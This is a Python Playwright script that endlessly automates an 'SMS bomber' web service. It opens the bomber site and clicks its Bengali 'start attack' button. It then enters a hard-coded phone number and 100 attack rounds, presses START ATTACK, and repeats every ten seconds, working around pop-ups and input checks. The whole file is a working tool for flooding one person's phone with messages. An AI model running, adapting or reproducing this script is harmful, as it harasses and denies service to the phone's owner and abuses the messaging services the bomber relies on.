import time
from playwright.sync_api import sync_playwright

URL = "https://sabuj-bomber-xxz.vercel.app"
TARGET_HOST = "sabuj-bomber-xxz.vercel.app"
PHONE_NUMBER = "018893283239"
ATTACK_ROUNDS = "100"
COOLDOWN_SEC = 10

BROWSER_ARGS = [
    "--no-sandbox",
    "--disable-dev-shm-usage",
    "--disable-gpu",
    "--no-zygote",
]


def return_to_target_site(context, main_page):
    for pg in list(context.pages):
        if pg != main_page:
            try:
                pg.close()
            except Exception:
                pass

    main_page.wait_for_timeout(600)
    current_url = main_page.url or ""
    if TARGET_HOST not in current_url:
        print(f"Redirected to external URL: {current_url} -> going back...", flush=True)
        try:
            main_page.go_back(wait_until="domcontentloaded", timeout=8000)
            main_page.wait_for_timeout(600)
        except Exception:
            pass

        if TARGET_HOST not in (main_page.url or ""):
            main_page.goto(URL, wait_until="domcontentloaded", timeout=30000)
            main_page.wait_for_timeout(600)


def apply_lightweight_routing(context):
    def handle_route(route):
        req_type = route.request.resource_type
        if req_type in ("image", "media"):
            route.abort()
        else:
            route.continue_()

    context.route("**/*", handle_route)


def clear_and_fill(page, field, value):
    field.scroll_into_view_if_needed(timeout=5000)
    field.click(timeout=5000)
    try:
        field.fill("", timeout=3000)
    except Exception:
        pass
    page.keyboard.press("Control+A")
    page.keyboard.press("Backspace")
    try:
        field.fill(value, timeout=5000)
    except Exception:
        page.keyboard.type(value, delay=15)

    try:
        if field.input_value(timeout=2000) != value:
            field.evaluate(
                """(el, val) => {
                    el.focus();
                    const proto = el.tagName === 'TEXTAREA'
                        ? window.HTMLTextAreaElement.prototype
                        : window.HTMLInputElement.prototype;
                    const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
                    if (setter) {
                        setter.call(el, val);
                    } else {
                        el.value = val;
                    }
                    el.dispatchEvent(new Event('input', { bubbles: true }));
                    el.dispatchEvent(new Event('change', { bubbles: true }));
                }""",
                value,
            )
    except Exception:
        pass


def wait_and_click_entry(main_page, timeout_sec=12):
    deadline = time.time() + timeout_sec
    while time.time() < deadline:
        for frame in main_page.frames:
            try:
                text_loc = frame.get_by_text("আক্রমণ শুরু করো", exact=False)
                if text_loc.count() > 0:
                    text_loc.first.scroll_into_view_if_needed(timeout=4000)
                    text_loc.first.click(timeout=5000)
                    return
            except Exception:
                pass

            try:
                btn_loc = frame.locator("button:visible, [role='button']:visible")
                if btn_loc.count() > 0:
                    btn_loc.first.scroll_into_view_if_needed(timeout=4000)
                    btn_loc.first.click(timeout=5000)
                    return
            except Exception:
                pass

        time.sleep(0.3)

    debug_page_state(main_page)
    raise RuntimeError("Entry button ('আক্রমণ শুরু করো') not visible in time.")


def find_inputs_across_frames(page, timeout_sec=10):
    deadline = time.time() + timeout_sec
    selector = "input:not([type='hidden']), textarea, [contenteditable='true'], [role='textbox']"
    retried = False
    while time.time() < deadline:
        for frame in page.frames:
            try:
                loc = frame.locator(selector)
                if loc.count() > 0:
                    return frame, loc
            except Exception:
                pass

        if not retried and (deadline - time.time()) < (timeout_sec * 0.5):
            retried = True
            try:
                body_txt = page.locator("body").inner_text(timeout=2000) or ""
                if "404" in body_txt or "DEPLOYMENT_NOT_FOUND" in body_txt:
                    print("Transient 404 detected after click, reloading...", flush=True)
                    page.reload(wait_until="domcontentloaded", timeout=20000)
            except Exception:
                pass

        time.sleep(0.3)
    return None, None


def debug_page_state(page):
    try:
        txt = page.locator("body").inner_text(timeout=3000) or ""
        clean = " ".join(txt.split())[:220]
        print(
            f"DEBUG -> url={page.url} | frames={len(page.frames)} | text={clean}",
            flush=True,
        )
    except Exception as e:
        print(f"DEBUG failed: {e}", flush=True)


def hold_on_page(main_page, seconds=10):
    print(f"Holding on current page for {seconds}s cooldown...", flush=True)
    end_time = time.time() + seconds
    while time.time() < end_time:
        remaining = max(0, int(end_time - time.time()))
        step_ms = min(5000, remaining * 1000)
        if step_ms <= 0:
            break
        try:
            main_page.wait_for_timeout(step_ms)
        except Exception:
            time.sleep(step_ms / 1000)


def run_step(context, main_page):
    print(f"Opening URL: {URL}", flush=True)
    main_page.goto(URL, wait_until="domcontentloaded", timeout=30000)
    try:
        main_page.wait_for_load_state("networkidle", timeout=5000)
    except Exception:
        pass
    main_page.wait_for_timeout(400)
    print("Current URL:", main_page.url, flush=True)

    wait_and_click_entry(main_page, timeout_sec=12)
    print("Clicked 'আক্রমণ শুরু করো'.", flush=True)

    return_to_target_site(context, main_page)

    target_frame, inputs = find_inputs_across_frames(main_page, timeout_sec=10)
    if inputs is None or inputs.count() == 0:
        debug_page_state(main_page)
        raise RuntimeError("Input fields not found after waiting.")

    clear_and_fill(main_page, inputs.nth(0), PHONE_NUMBER)
    print(f"Filled phone number: {PHONE_NUMBER}", flush=True)

    if inputs.count() > 1:
        clear_and_fill(main_page, inputs.nth(1), ATTACK_ROUNDS)
        print(f"Filled attack rounds: {ATTACK_ROUNDS}", flush=True)

    start_btn = target_frame.get_by_text("START ATTACK", exact=False)
    if start_btn.count() > 0:
        start_btn.first.click(timeout=8000)
    else:
        target_frame.locator("button:visible").last.click(timeout=8000)
    print("Clicked START ATTACK button.", flush=True)

    hold_on_page(main_page, COOLDOWN_SEC)


def create_session(p):
    browser = p.chromium.launch(headless=True, args=BROWSER_ARGS)
    context = browser.new_context(viewport={"width": 390, "height": 844})
    apply_lightweight_routing(context)
    page = context.new_page()
    page.set_default_timeout(15000)
    return browser, context, page


def close_session(browser, context):
    for obj in (context, browser):
        if obj is not None:
            try:
                obj.close()
            except Exception:
                pass


def main():
    print("BOT STARTED", flush=True)
    print("Single-session continuous loop initialized", flush=True)

    while True:
        browser = None
        context = None
        try:
            with sync_playwright() as p:
                browser, context, page = create_session(p)
                print("Playwright session ready.", flush=True)
                while True:
                    run_step(context, page)
        except Exception as e:
            print(f"ERROR: {e}", flush=True)
            close_session(browser, context)
            time.sleep(1)


if __name__ == "__main__":
    main()
